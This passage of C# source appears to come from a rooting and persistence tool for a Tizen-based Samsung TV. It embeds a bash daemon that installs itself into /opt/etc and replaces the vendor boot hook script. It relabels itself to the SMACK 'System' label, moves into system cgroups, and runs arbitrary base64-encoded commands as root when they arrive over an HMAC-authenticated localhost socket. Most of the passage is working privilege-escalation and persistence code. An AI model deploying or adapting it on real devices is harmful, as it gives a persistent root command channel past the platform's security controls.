CAT=$(command -v cat 2>&1) >> /tmp/vetro-hook-debug.txt; echo BASH=$(command -v bash 2>&1) >> /tmp/vetro-hook-debug.txt; echo SETSID=$(command -v setsid 2>&1) >> /tmp/vetro-hook-debug.txt; echo INLINE=$([ -s /tmp/vetro-agent-inline.sh ] && echo yes || echo no) >> /tmp/vetro-hook-debug.txt\");");
            L.Add("  system(\"mkdir -p /opt/usr/media/vprobe 2>/dev/null; cp /tmp/vetro-hook-debug.txt /opt/usr/media/vprobe/hook-debug.txt 2>/dev/null; cp /tmp/vetro-hook-debug.txt /opt/usr/media/vprobe/vetro-hook-debug.txt 2>/dev/null; cp /tmp/vetro-hook-stderr.txt /tmp/vetro-hook-stdout.txt /tmp/vetro-hook-ran /opt/usr/media/vprobe/ 2>/dev/null; chmod 0644 /opt/usr/media/vprobe/hook-debug.txt /opt/usr/media/vprobe/vetro-hook-debug.txt /opt/usr/media/vprobe/vetro-hook-stderr.txt /opt/usr/media/vprobe/vetro-hook-stdout.txt /opt/usr/media/vprobe/vetro-hook-ran 2>/dev/null; chsmack -a User::Pkg::org.vetro.physmap /opt/usr/media/vprobe/hook-debug.txt /opt/usr/media/vprobe/vetro-hook-debug.txt /opt/usr/media/vprobe/vetro-hook-stderr.txt /opt/usr/media/vprobe/vetro-hook-stdout.txt /opt/usr/media/vprobe/vetro-hook-ran 2>/dev/null\");");
            L.Add("  system(\"(sleep 3; mkdir -p /opt/usr/media/vprobe 2>/dev/null; cp /tmp/vetro-hook-debug.txt /opt/usr/media/vprobe/hook-debug.txt 2>/dev/null; cp /tmp/vetro-hook-debug.txt /opt/usr/media/vprobe/vetro-hook-debug.txt 2>/dev/null; cp /tmp/vetro-hook-stderr.txt /tmp/vetro-hook-stdout.txt /tmp/vetro-hook-ran /opt/usr/media/vprobe/ 2>/dev/null; cp /tmp/vetro-boot-breadcrumb.txt /opt/usr/media/vprobe/vetro-boot-breadcrumb.txt 2>/dev/null; chmod 0644 /opt/usr/media/vprobe/hook-debug.txt /opt/usr/media/vprobe/vetro-hook-debug.txt /opt/usr/media/vprobe/vetro-hook-stderr.txt /opt/usr/media/vprobe/vetro-hook-stdout.txt /opt/usr/media/vprobe/vetro-hook-ran /opt/usr/media/vprobe/vetro-boot-breadcrumb.txt 2>/dev/null; chsmack -a User::Pkg::org.vetro.physmap /opt/usr/media/vprobe/hook-debug.txt /opt/usr/media/vprobe/vetro-hook-debug.txt /opt/usr/media/vprobe/vetro-hook-stderr.txt /opt/usr/media/vprobe/vetro-hook-stdout.txt /opt/usr/media/vprobe/vetro-hook-ran /opt/usr/media/vprobe/vetro-boot-breadcrumb.txt 2>/dev/null) >/dev/null 2>&1 &\");");
            L.Add("  exit 0");
            L.Add("}");
            L.Add("");
            return string.Join("\n", L.ToArray());
        }

        private static string AwkStr(string s)
        {
            return s.Replace("\\", "\\\\").Replace("\"", "\\\"");
        }
        internal const string DAEMON = "/opt/etc/vetro-agent.sh";
        internal const string HOOK_DAEMON = "/opt/usr/media/vprobe/vetro-agent-hook.sh";
        internal const string AgentDaemonScript = @"# Vetro physmap root agent daemon (bash) v2.12.33 VETRO_AGENT_SMACK_HAT.
BREAD=/tmp/vetro-hook-ran
{ echo ""=== $(date 2>/dev/null) pid=$$ uid=$(id -u 2>/dev/null) gid=$(id -g 2>/dev/null)""; echo ""label=$(cat /proc/self/attr/current 2>/dev/null)""; echo ""id=$(id 2>&1)""; echo ""cmd=$(tr '\\0' ' ' < /proc/$$/cmdline 2>/dev/null | head -c 160)""; } >> """"$BREAD"""" 2>/dev/null
export PATH=/usr/bin:/bin:/usr/sbin:/sbin
export LD_LIBRARY_PATH=/dev/shm:/usr/lib/systemd
export DBUS_SYSTEM_BUS_ADDRESS='kernel:path=/sys/fs/kdbus/0-system/bus;unix:path=/run/dbus/system_bus_socket'
CFG=/opt/usr/home/owner/share/vetro-physmap-agent.json
ST1=/tmp/vetro-root-agent.txt
ST2=/opt/usr/media/vprobe/root-agent-status.txt
STATE=/tmp/.vetro-agent-state
LOCK=/dev/shm/.vetro-agent.lock
AGENTLOG=/dev/shm/vetro-agent-lock.log
if ! ( : >> ""$AGENTLOG"" ) 2>/dev/null; then LOCK=/opt/usr/media/vprobe/.vetro-agent.lock; AGENTLOG=/opt/usr/media/vprobe/vetro-agent-lock.log; fi
CONNERR=/tmp/.va-conn.$$
RELABELERR=/tmp/.va-relabel.$$
NEWLABEL=System
MAXOUT=1048576
mkdir -p /opt/usr/media/vprobe 2>/dev/null
if [ -f /opt/usr/apps/org.vetro.physmap/bin/dotnet1720 ]; then cp -f /opt/usr/apps/org.vetro.physmap/bin/dotnet1720 /dev/shm/vetro-dotnet1720 2>/dev/null; chmod 0755 /dev/shm/vetro-dotnet1720 2>/dev/null; fi
if [ -f /opt/usr/apps/org.vetro.physmap/bin/libsystemd-shared-244.so ]; then cp -f /opt/usr/apps/org.vetro.physmap/bin/libsystemd-shared-244.so /dev/shm/libsystemd-shared-244.so 2>/dev/null; fi
alog() { printf '%s %s\n' ""$(date +%H:%M:%S)"" ""$*"" >> ""$AGENTLOG"" 2>/dev/null; }
if ! mkdir ""$LOCK"" 2>/dev/null; then
  old=$(cat ""$LOCK/pid"" 2>/dev/null)
  if [ -n ""$old"" ] && kill -0 ""$old"" 2>/dev/null; then
    case ""$(tr '\0' ' ' < /proc/$old/cmdline 2>/dev/null)"" in
      *""VETRO_AGENT_SMACK_HAT"") alog ""lock-held pid=$old exit""; exit 0;;
    esac
  fi
  alog ""lock-stale old=$old moving""
  mv ""$LOCK"" ""$LOCK.stale.$$"" 2>/dev/null || alog ""lock-mv-fail err=$?""
  if ! mkdir ""$LOCK"" 2>/dev/null; then alog ""lock-mkdir-fail err=$?""; rm -rf ""$LOCK.stale.$$"" 2>/dev/null; exit 0; fi
  rm -rf ""$LOCK.stale.$$"" 2>/dev/null
fi
echo $$ > ""$LOCK/pid"" 2>/dev/null || alog ""lock-pid-write-fail err=$?""
alog ""lock-acquired pid=$$""
trap 'rm -rf ""$LOCK""' EXIT
for p in /proc/[0-9]*; do
  pd=""${p#/proc/}""
  [ ""$pd"" = ""$$"" ] && continue
  c=""$(tr '\0' ' ' < ""$p/cmdline"" 2>/dev/null)""
  case ""$c"" in *""VETRO_AGENT_SMACK_HAT"") alog ""kill-dup pid=$pd""; kill -9 ""$pd"" 2>/dev/null;; esac
done
rm -rf /opt/etc/.vetro-agent.lock /tmp/.vetro-agent.lock 2>/dev/null
cg0=$(cat /proc/self/cgroup 2>/dev/null | tr '\n' ',')
cgtry=0; cgok=0; cgoklist=""""; cgfaillist="""";
ORIGLABEL=$(cat /proc/self/attr/current 2>/dev/null | tr -d '\0\n')
printf '%s' System > /proc/self/attr/current 2>/dev/null
for cgp in /sys/fs/cgroup/systemd/cgroup.procs /sys/fs/cgroup/freezer/cgroup.procs /sys/fs/cgroup/cpu,cpuacct/cgroup.procs /sys/fs/cgroup/net_cls/cgroup.procs /sys/fs/cgroup/devices/cgroup.procs /sys/fs/cgroup/blkio/cgroup.procs /sys/fs/cgroup/cpuset/cgroup.procs /sys/fs/cgroup/unified/cgroup.procs /sys/fs/cgroup/systemd/tasks /sys/fs/cgroup/cpu,cpuacct/tasks; do
  cgtry=$((cgtry + 1))
  if echo ""$$"" > ""$cgp"" 2>/dev/null; then cgok=$((cgok + 1)); cgoklist=""${cgoklist}${cgp};""; else cgfaillist=""${cgfaillist}${cgp};""; fi
done
printf '%s' ""$ORIGLABEL"" > /proc/self/attr/current 2>/dev/null
cg1=$(cat /proc/self/cgroup 2>/dev/null | tr '\n' ',')
printf 'move=%s/%s ok=[%s] fail=[%s] orig=%s from=[%s] to=[%s]\n' ""$cgok"" ""$cgtry"" ""$cgoklist"" ""$cgfaillist"" ""$ORIGLABEL"" ""$cg0"" ""$cg1"" > /opt/usr/media/vprobe/root-agent-cgroup.txt 2>/dev/null
uid=0; euid=0; gid=0; egid=0; cap=0
while read -r k v1 v2 v3 v4; do
  case ""$k"" in
    Uid:) uid=""$v1""; euid=""${v2:-$v1}"";;
    Gid:) gid=""$v1""; egid=""${v2:-$v1}"";;
    CapEff:) cap=""$v1"";;
  esac
done < /proc/self/status
TRIEDRELABEL=0
RELABEL_TRIES=0
stat() {
  printf '%s\n' ""$1"" > ""$STATE"" 2>/dev/null
  local line
  line=""$(date +%H:%M:%S) $1 pid=$$ uid=$uid""
  printf '%s\n' ""$line"" > ""$ST1"" 2>/dev/null
  printf '%s\n' ""$line"" > ""$ST2"" 2>/dev/null
}
hb() {
  while :; do
    sleep 3
    local s
    s=$(cat ""$STATE"" 2>/dev/null)
    printf 'hb %s %s pid=$$ uid=$uid\n' ""$(date +%H:%M:%S)"" ""$s"" > ""$ST2"" 2>/dev/null
    printf 'hb %s %s pid=$$ uid=$uid\n' ""$(date +%H:%M:%S)"" ""$s"" > ""$ST1"" 2>/dev/null
  done
}
emit_hex() {
  local h=""$1"" i
  for ((i=0;i<${#h};i+=2)); do printf ""\\x${h:i:2}""; done
}
hmac_of() {
  local out
  out=$( { emit_hex ""$1""; printf '\0%s' ""$2""; } | openssl dgst -sha256 -mac HMAC -macopt ""hexkey:$SECRET_HEX"" 2>/dev/null )
  out=""${out##*= }""
  printf '%s' ""${out//[[:space:]]/}""
}
send_frame() {
  local payload=""$1"" mac
  mac=$(hmac_of ""$NONCE"" ""$payload"")
  printf '%s\t%s\n' ""$payload"" ""$mac"" >&3
}
verify_frame() {
  local line=""$1"" payload obs exp
  payload=""${line%$'\t'*}""
  obs=""${line##*$'\t'}""
  exp=$(hmac_of ""$NONCE"" ""$payload"")
  [ -n ""$exp"" ] && [ ""$obs"" = ""$exp"" ] || return 1
  printf '%s' ""$payload""
}
exec_cmd() {
  local seq=""$1"" tms=""$2"" b64=""$3"" cmd outf errf flg cpid kpid ec to ts outb64 errb64
  cmd=$(printf '%s' ""$b64"" | base64 -d 2>/dev/null)
  outf=""/tmp/.va-out.$$""; errf=""/tmp/.va-err.$$""; flg=""/tmp/.va-to.$$""
  rm -f ""$outf"" ""$errf"" ""$flg""
  setsid /bin/sh -c ""$cmd"" >""$outf"" 2>""$errf"" &
  cpid=$!
  ts=$(( (tms + 999) / 1000 ))
  [ ""$ts"" -lt 1 ] && ts=1
  ( sleep ""$ts""; : > ""$flg""; kill -9 -- ""-$cpid"" 2>/dev/null; kill -9 ""$cpid"" 2>/dev/null ) 2>/dev/null &
  kpid=$!
  wait ""$cpid"" 2>/dev/null
  ec=$?
  kill ""$kpid"" 2>/dev/null
  if [ -f ""$flg"" ]; then to=1; ec=124; else to=0; fi
  outb64=$(head -c ""$MAXOUT"" ""$outf"" 2>/dev/null | base64 | tr -d '\n')
  errb64=$(head -c ""$MAXOUT"" ""$errf"" 2>/dev/null | base64 | tr -d '\n')
  rm -f ""$outf"" ""$errf"" ""$flg""
  send_frame ""RESULT""$'\t'""$seq""$'\t'""$ec""$'\t'""$to""$'\t'""$outb64""$'\t'""$errb64""
}
hb &
stat ""starting""
cached_port=""""; cached_hex="""";
while :; do
  cfg=$(cat ""$CFG"" 2>/dev/null)
  port=$(printf '%s' ""$cfg"" | sed -n 's/.*""port""[[:space:]]*:[[:space:]]*\([0-9][0-9]*\).*/\1/p')
  SECRET_HEX=$(printf '%s' ""$cfg"" | sed -n 's/.*""secret_hex""[[:space:]]*:[[:space:]]*""\([0-9a-fA-F]*\)"".*/\1/p')
  if [ -z ""$port"" ] || [ -z ""$SECRET_HEX"" ]; then
    if [ -n ""$cached_port"" ] && [ -n ""$cached_hex"" ]; then
      port=""$cached_port""; SECRET_HEX=""$cached_hex""
    else
      if [ -z ""$cfg"" ]; then stat ""waiting for config""; else stat ""bad config""; fi
      sleep 2; continue
    fi
  else
    cached_port=""$port""; cached_hex=""$SECRET_HEX""
  fi
  curlabel=$(cat /proc/self/attr/current 2>/dev/null | tr -d '\0\n')
  stat ""connecting 127.0.0.1:$port lbl=$curlabel uid=$uid""
  e4=""""; e6=""""
  if ! { exec 3<>""/dev/tcp/127.0.0.1/$port""; } 2>""$CONNERR""; then
    e4=$(tr '\n' ' ' < ""$CONNERR"" 2>/dev/null)
    e4=""${e4##*: }""; e4=""${e4:0:50}""
    stat ""v4fail [$e4] trying v6 u=$uid cap=$cap lbl=$curlabel""
    if ! { exec 3<>""/dev/tcp/::ffff:127.0.0.1/$port""; } 2>""$CONNERR""; then
      e6=$(tr '\n' ' ' < ""$CONNERR"" 2>/dev/null)
      e6=""${e6##*: }""; e6=""${e6:0:50}""
      porthex=$(printf '%04X' ""$port"")
      listen=$(awk -v p=""$porthex"" '$4==""0A"" && ($2==""0100007F:"" p || $2==""00000000:"" p){c++} END{print c+0}' /proc/net/tcp 2>/dev/null)
      if [ ""$curlabel"" != ""$NEWLABEL"" ] && [ ""$RELABEL_TRIES"" -lt 2 ]; then
        RELABEL_TRIES=$((RELABEL_TRIES + 1))
        if printf '%s' ""$NEWLABEL"" > /proc/self/attr/current 2>""$RELABELERR""; then
          lbl2=$(cat /proc/self/attr/current 2>/dev/null | tr -d '\0\n')
          stat ""fail v4=[$e4] v6=[$e6] u=$uid cap=$cap lbl=$curlabel nd=$listen rl=$lbl2""
          sleep 1; continue
        else
          rerr=$(tr '\n' ' ' < ""$RELABELERR"" 2>/dev/null)
          rerr=""${rerr##*: }""; rerr=""${rerr:0:40}""
          stat ""fail v4=[$e4] v6=[$e6] u=$uid cap=$cap lbl=$curlabel nd=$listen rle=[$rerr]""
          sleep 2; continue
        fi
      fi
      stat ""fail v4=[$e4] v6=[$e6] u=$uid cap=$cap lbl=$curlabel nd=$listen""
      sleep 2; continue
    else
      stat ""connected via v6 after v4=[$e4] u=$uid cap=$cap lbl=$curlabel""
    fi
  fi
  hello=""""
  IFS= read -r -u 3 -t 10 hello || true
  proto=""${hello%%$'\t'*}""
  NONCE=""${hello#*$'\t'}""
  if [ ""$proto"" != ""SAMSUNG-TV-ROOT/1"" ] || [ ${#NONCE} -ne 64 ]; then
    exec 3<&- 3>&- 2>/dev/null
    stat ""bad hello""; sleep 2; continue
  fi
  pid=$$
  uid=0; euid=0; gid=0; egid=0; cap=0
  while read -r k v1 v2 v3 v4; do
    case ""$k"" in
      Uid:) uid=""$v1""; euid=""${v2:-$v1}"";;
      Gid:) gid=""$v1""; egid=""${v2:-$v1}"";;
      CapEff:) cap=""$v1"";;
    esac
  done < /proc/self/status
  printf '%s' _ > /proc/self/attr/current 2>/dev/null || true
  label=$(cat /proc/self/attr/current 2>/dev/null | tr -d '\0\n')
  smackb64=$(printf '%s' ""$label"" | base64 | tr -d '\n')
  send_frame ""AUTH""$'\t'""$pid""$'\t'""$uid""$'\t'""$euid""$'\t'""$gid""$'\t'""$egid""$'\t'""$cap""$'\t'""$smackb64""
  stat ""connected pid=$pid uid=$uid port=$port lbl=$label""
  while IFS= read -r -u 3 line; do
    [ -z ""$line"" ] && continue
    payload=$(verify_frame ""$line"") || { stat ""bad frame""; break; }
    kind=""${payload%%$'\t'*}""
    rest=""${payload#*$'\t'}""
    seq=""${rest%%$'\t'*}""
    rest2=""${rest#*$'\t'}""
    case ""$kind"" in
      EXEC)
        tms=""${rest2%%$'\t'*}""
        b64=""${rest2#*$'\t'}""
        exec_cmd ""$seq"" ""$tms"" ""$b64""
        ;;
      PING)
        send_frame ""PONG""$'\t'""$seq""$'\t'""$uid""$'\t'""$euid""$'\t'""$gid""$'\t'""$egid""
        ;;
      SHUTDOWN)
        send_frame ""BYE""$'\t'""$seq""
        break
        ;;
      *)
        stat ""unknown frame $kind""; break
        ;;
    esac
  done
  exec 3<&- 3>&- 2>/dev/null
  stat ""disconnected; reconnecting""
  sleep 2
done
";

        internal static string InstallDaemon()
        {
            try
            {
                try { Directory.CreateDirectory("/opt/etc"); } catch { }
                try { Directory.CreateDirectory("/opt/usr/media/vprobe"); } catch { }
                byte[] b = new UTF8Encoding(false).GetBytes(AgentDaemonScript);
                string tmp = DAEMON + ".tmp";
                File.WriteAllBytes(tmp, b);
                Native.chmod(tmp, 493);
                File.Move(tmp, DAEMON, true);
                Native.chmod(DAEMON, 493);
                try { if (Directory.Exists("/opt/etc/.vetro-agent.lock")) Directory.Delete("/opt/etc/.vetro-agent.lock", true); } catch { }
                try { if (Directory.Exists("/tmp/.vetro-agent.lock")) Directory.Delete("/tmp/.vetro-agent.lock", true); } catch { }
                byte[] after = File.ReadAllBytes(DAEMON);
                bool same = BytesEqual(after, b);
                string hookCopy = "hookcopy=no";
                try
                {
                    string htmp = HOOK_DAEMON + ".tmp";
                    File.WriteAllBytes(htmp, after);
                    Native.chmod(htmp, 493);
                    File.Move(htmp, HOOK_DAEMON, true);
                    Native.chmod(HOOK_DAEMON, 493);
                    try { Native.system("chsmack -a _ " + HOOK_DAEMON + " 2>/dev/null"); } catch { }
                    byte[] hookAfter = File.ReadAllBytes(HOOK_DAEMON);
                    hookCopy = BytesEqual(hookAfter, after) ? "hookcopy=ok" : "hookcopy=verify-failed";
                }
                catch (Exception hx) { hookCopy = "hookcopy=err:" + hx.GetType().Name; }
                return (same ? "DAEMON=INSTALLED" : "DAEMON=FAILED-VERIFY") + " sha=" + Sha256Hex(after).Substring(0, 16) + " size=" + after.Length + " " + hookCopy;
            }
            catch (Exception e) { return "DAEMON=ERROR " + e.GetType().Name + ": " + e.Message; }
        }

        internal static string StartDaemonCmd()
        {
            return "setsid /bin/bash -c \"$(cat " + DAEMON + ")\" >/dev/null 2>&1 &";
        }

        internal static string Sha256Hex(byte[] d)
        {
            using (var h = SHA256.Create())
            {
                byte[] r = h.ComputeHash(d);
                var sb = new StringBuilder(64);
                for (int i = 0; i < r.Length; i++) sb.Append(r[i].ToString("x2"));
                return sb.ToString();
            }
        }
        private static bool BytesEqual(byte[] a, byte[] b)
        {
            if (a == null || b == null || a.Length != b.Length) return false;
            for (int i = 0; i < a.Length; i++) if (a[i] != b[i]) return false;
            return true;
        }
        internal const string BOOTMARK3 = "/opt/usr/home/owner/content/Documents/vetro-persist-boot.txt";
        internal const string BOOTMARK4 = "/opt/etc/persist-boot.txt";
        internal static string ReadBootMark()
        {
            string[] paths = { BOOTMARK4, BOOTMARK, BOOTMARK2, BOOTMARK3 };
            foreach (string p in paths)
            {
                try { if (File.Exists(p)) { string t = File.ReadAllText(p).Trim(); if (t.Length > 0) return t; } } catch { }
            }
            string probe = "";
            foreach (string p in paths)
            {
                int fd = Native.open(p, 0);
                if (fd >= 0) { Native.close(fd); probe += "ok"; }
                else { int e = Native.Errno(); probe += (e == 13 ? "EACCES" : (e == 2 ? "ENOENT" : ("E" + e))) + ","; }
            }
            return "none [open:" + probe.TrimEnd(',') + "]";
        }

        internal static bool HookMarkerValid(string mk)
        {
            Match m = Regex.Match(mk ?? "", @"hook=(\d+)\.(\d+)\.(\d+)");
            int maj, min, pat;
            if (!m.Success || !int.TryParse(m.Groups[1].Value, out maj) || !int.TryParse(m.Groups[2].Value, out min) || !int.TryParse(m.Groups[3].Value, out pat)) return false;
            if (maj != 2 || min < 9) return false;
            if (min == 9 && pat < 49) return false;
            return true;
        }
        internal static bool HookMarkerSupportsDaemonHook(string mk)
        {
            Match m = Regex.Match(mk ?? "", @"hook=(\d+)\.(\d+)\.(\d+)");
            int maj, min, pat;
            if (!m.Success || !int.TryParse(m.Groups[1].Value, out maj) || !int.TryParse(m.Groups[2].Value, out min) || !int.TryParse(m.Groups[3].Value, out pat)) return false;
            if (maj > 2) return true;
            if (maj != 2) return false;
            return min > 12 || (min == 12 && pat >= 1);
        }
        private static bool ProcIsRoot(int pid)
        {
            try
            {
                foreach (string l in File.ReadAllLines("/proc/" + pid + "/status"))
                    if (l.StartsWith("Uid:"))
                    {
                        string[] pp = l.Split(new char[] { ' ', '\t' }, StringSplitOptions.RemoveEmptyEntries);
                        return pp.Length > 1 && pp[1] == "0";
                    }
            }
            catch { }
            return false;
        }
        private static int ReadLockPid()
        {
            string[] lpaths = { "/dev/shm/.vetro-agent.lock/pid", "/opt/usr/media/vprobe/.vetro-agent.lock/pid", "/opt/etc/.vetro-agent.lock/pid", "/tmp/.vetro-agent.lock/pid" };
            for (int i = 0; i < lpaths.Length; i++)
            {
                try
                {
                    if (!File.Exists(lpaths[i])) continue;
                    int pid;
                    if (int.TryParse(File.ReadAllText(lpaths[i]).Trim(), out pid) && pid > 1) return pid;
                }
                catch { }
            }
            return -1;
        }
        internal static bool LiveRootDaemon()
        {
            try
            {
                int lpid = ReadLockPid();
                if (lpid > 1 && ProcIsRoot(lpid)) return true;
                string statusPath = "/opt/usr/media/vprobe/root-agent-status.txt";
                DateTime mt = DateTime.MinValue;
                try { if (File.Exists(statusPath)) mt = File.GetLastWriteTime(statusPath); } catch { }
                if (mt == DateTime.MinValue || Math.Abs((DateTime.Now - mt).TotalSeconds) > 20.0) return false;
                string st = "";
                try { st = File.ReadAllText(statusPath).Trim(); } catch { }
                if (st.Length == 0) return false;
                Match m = Regex.Match(st, @"pid=(\d+) uid=0");
                if (!m.Success) return false;
                int pid = int.Parse(m.Groups[1].Value);
                if (lpid > 1 && pid == lpid) return true;
                if (lpid <= 1 && ProcIsRoot(pid)) return true;
            }
            catch { }
            return false;
        }
        internal static bool DaemonAlive()
        {
            try
            {
                int lpid = ReadLockPid();
                if (lpid > 1)
                {
                    if (Directory.Exists("/proc/" + lpid)) return true;
                    return LiveRootDaemon();
                }
                return LiveRootDaemon();
            }
            catch { }
            return false;
        }
        internal static bool BootHookActive(out string info)
        {
            info = "";
            try
            {
                if (!File.Exists(BOOTMARK4)) return false;
                string mk = File.ReadAllText(BOOTMARK4).Trim();
                if (!HookMarkerValid(mk)) return false;
                Match m = Regex.Match(mk, @"uptime=([0-9.]+)");
                double mu;
                if (!m.Success || !double.TryParse(m.Groups[1].Value, System.Globalization.NumberStyles.Float, System.Globalization.CultureInfo.InvariantCulture, out mu)) return false;
                Match bm = Regex.Match(mk, @"boot=([0-9a-fA-F-]+)");
                if (bm.Success)
                {
                    string curBid = File.ReadAllText("/proc/sys/kernel/random/boot_id").Trim();
                    if (curBid.Length == 0 || bm.Groups[1].Value != curBid) return false;
                }
                else
                {
                    string up = File.ReadAllText("/proc/uptime").Trim();
                    string[] parts = up.Split(new char[] { ' ', '\t' }, StringSplitOptions.RemoveEmptyEntries);
                    double cu;
                    if (parts.Length < 1 || !double.TryParse(parts[0], System.Globalization.NumberStyles.Float, System.Globalization.CultureInfo.InvariantCulture, out cu)) return false;
                    if (mu > cu + 1.0 || cu - mu > 180.0) return false;
                }
                info = mk;
                return true;
            }
            catch { return false; }
        }

        internal const string KNOWN_VENDOR_SHA = "c6369e7dec69408e176daa252d436acf6f8e265f560504d8bd831c8023c71d61";
        internal const string TF_FALLBACK_SHA = "ac84f1b2ecfa5ddefa20b364fd4c6c4407ab202df7cf11db17ebcd43c04c4b8d";

        private static int LineCount(string t)
        {
            t = t.TrimEnd('\n', '\r');
            if (t.Length == 0) return 0;
            int n = 1; foreach (char c in t) if (c == '\n') n++;
            return n;
        }

        private static bool IsVendorScript(byte[] b, string t)
        {
            if (Sha256Hex(b) == KNOWN_VENDOR_SHA || Sha256Hex(b) == TF_FALLBACK_SHA) return true;
            return b.Length > 0 && b.Length <= 4096 && t.StartsWith("#!/bin/bash")
                && t.IndexOf("/proc/target_version", StringComparison.Ordinal) >= 0
                && LineCount(t) <= 8;
        }

        private static bool HasToolMarker(string t)
        {
            return t.IndexOf(UPDATE_MARK, StringComparison.Ordinal) >= 0
                || t.IndexOf(MARK, StringComparison.Ordinal) >= 0
                || t.IndexOf(TF_MARK, StringComparison.Ordinal) >= 0
                || t.IndexOf(DISPATCHER_MARK, StringComparison.Ordinal) >= 0;
        }

        internal static string Install()
        {
            if (!File.Exists(HOOK))
                return "HOOK=NO-FILE (" + HOOK + " missing; no change)";
            if (!Directory.Exists("/opt/etc"))
                return "HOOK=NO-DIR (/opt/etc missing; no change)";
            byte[] cur = File.ReadAllBytes(HOOK);
            string curText = Encoding.UTF8.GetString(cur);
            bool oursSingle = curText.IndexOf(MARK, StringComparison.Ordinal) >= 0;
            bool vetroLock = curText.IndexOf(UPDATE_MARK, StringComparison.Ordinal) >= 0;
            bool tizenforge = curText.IndexOf(TF_MARK, StringComparison.Ordinal) >= 0;
            bool dispatcher = curText.IndexOf(DISPATCHER_MARK, StringComparison.Ordinal) >= 0;
            bool vendor = false;
            bool recovered = false; string recFrom = "";
            if (!HasToolMarker(curText))
            {
                vendor = IsVendorScript(cur, curText);
                if (!vendor)
                {
                    string curSha = Sha256Hex(cur);
                    string[] cands = { BAK, UPDATE_OLD_BAK, OLD_BAK };
                    for (int ci = 0; ci < cands.Length; ci++)
                    {
                        try
                        {
                            string cand = cands[ci];
                            if (!File.Exists(cand)) continue;
                            byte[] cb = File.ReadAllBytes(cand);
                            string ct = Encoding.UTF8.GetString(cb);
                            if (HasToolMarker(ct) || !IsVendorScript(cb, ct)) continue;
                            string rtmp = HOOK + ".vetro-restore.tmp";
                            File.WriteAllBytes(rtmp, cb);
                            Native.chmod(rtmp, 493);
                            File.Move(rtmp, HOOK, true);
                            Native.chmod(HOOK, 493);
                            cur = cb; curText = ct; recovered = true; recFrom = Path.GetFileName(cand); vendor = true;
                            break;
                        }
                        catch { }
                    }
                    if (!recovered)
                        return "HOOK=UNKNOWN-SCRIPT size=" + cur.Length + " sha=" + curSha + " (no change)";
                }
            }
            try
            {
                if (!Directory.Exists(HOOK_DIR)) Directory.CreateDirectory(HOOK_DIR);
                Native.chmod(HOOK_DIR, 493);
            }
            catch { return "HOOK=DIR-FAILED (" + HOOK_DIR + " unavailable; no change)"; }
            // Canonical vendor backup: current vendor script or a legacy backup that is not a tool hook.
            if (!File.Exists(BAK))
            {
                byte[] vbytes = vendor ? cur : null;
                if (vbytes == null)
                {
                    string[] legacy = { UPDATE_OLD_BAK, OLD_BAK };
                    foreach (string c in legacy)
                    {
                        try
                        {
                            if (!File.Exists(c)) continue;
                            byte[] cb = File.ReadAllBytes(c);
                            string ct = Encoding.UTF8.GetString(cb);
                            if (HasToolMarker(ct) || !IsVendorScript(cb, ct)) continue;
                            vbytes = cb; break;
                        }
                        catch { }
                    }
                }
                if (vbytes != null)
                {
                    try
                    {
                        string btmp = BAK + ".tmp";
                        File.WriteAllBytes(btmp, vbytes);
                        Native.chmod(btmp, 420);
                        File.Move(btmp, BAK, true);
                        Native.chmod(BAK, 420);
                    }
                    catch { }
                }
            }
            try { if (File.Exists(BAK) && !File.Exists(UPDATE_OLD_BAK)) { File.Copy(BAK, UPDATE_OLD_BAK, true); Native.chmod(UPDATE_OLD_BAK, 420); } } catch { }
            // Migrate another tool's single-file hook to its own file; never overwrite an existing hook file.
            try
            {
                if (vetroLock && !File.Exists(HOOK_UPDATE_FILE))
                {
                    string utmp = HOOK_UPDATE_FILE + ".tmp";
                    File.WriteAllBytes(utmp, cur);
                    Native.chmod(utmp, 420);
                    File.Move(utmp, HOOK_UPDATE_FILE, true);
                    Native.chmod(HOOK_UPDATE_FILE, 420);
                }
                if (tizenforge && !File.Exists(HOOK_TF_FILE))
                {
                    string ttmp = HOOK_TF_FILE + ".tmp";
                    File.WriteAllBytes(ttmp, cur);
                    Native.chmod(ttmp, 420);
                    File.Move(ttmp, HOOK_TF_FILE, true);
                    Native.chmod(HOOK_TF_FILE, 420);
                }
            }
            catch { }
            byte[] hookBytes = new UTF8Encoding(false).GetBytes(HookScript());
            try
            {
                string htmp = HOOK_FILE + ".vetro.tmp";
                File.WriteAllBytes(htmp, hookBytes);
                Native.chmod(htmp, 420);
                if (File.Exists(HOOK_FILE) && BytesEqual(File.ReadAllBytes(HOOK_FILE), hookBytes)) File.Delete(htmp);
                else File.Move(htmp, HOOK_FILE, true);
                Native.chmod(HOOK_FILE, 420);
            }
            catch { return "HOOK=FAILED-VERIFY (hook file write failed)"; }
            byte[] hookAfter = File.Exists(HOOK_FILE) ? File.ReadAllBytes(HOOK_FILE) : new byte[0];
            bool same = BytesEqual(hookAfter, hookBytes);
            if (!same) return "HOOK=FAILED-VERIFY hook_sha=" + Sha256Hex(hookAfter).Substring(0, 16);
            byte[] dispBytes = new UTF8Encoding(false).GetBytes(DispatcherScript());
            bool dispSame;
            try
            {
                string tmp = HOOK + ".vetro.tmp";
                File.WriteAllBytes(tmp, dispBytes);
                Native.chmod(tmp, 511);
                if (File.Exists(HOOK) && BytesEqual(File.ReadAllBytes(HOOK), dispBytes)) File.Delete(tmp);
                else File.Move(tmp, HOOK, true);
                Native.chmod(HOOK, 511);
                byte[] after = File.ReadAllBytes(HOOK);
                dispSame = BytesEqual(after, dispBytes);
            }
            catch { return "HOOK=FAILED-VERIFY (dispatcher write failed)"; }
            byte[] bak = File.Exists(BAK) ? File.ReadAllBytes(BAK) : null;
            try { Directory.CreateDirectory("/opt/usr/media/vprobe"); } catch { }
            string kind = oursSingle ? "already ours"
                : (vetroLock ? "backup saved: vetro-update-lock"
                : (tizenforge ? "backup saved: tizenforge"
                : (dispatcher ? "dispatcher present" : "backup saved: vendor")));
            return (dispSame ? "HOOK=INSTALLED" : "HOOK=FAILED-VERIFY")
                + " (" + kind + ")"
                + " hook_sha=" + Sha256Hex(hookAfter).Substring(0, 16)
                + " dispatcher_sha=" + Sha256Hex(dispBytes).Substring(0, 16)
                + " backup_sha=" + (bak != null ? Sha256Hex(bak).Substring(0, 16) : "none")
                + " size=" + hookAfter.Length
                + (recovered ? " recovered=" + recFrom : "");
        }

        internal static string RunDiag()
        {
            try
            {
                string sh = "PATH=/usr/bin:/bin:/usr/sbin:/sbin\nexport LD_LIBRARY_PATH=/dev/shm:/usr/lib/systemd\n" +
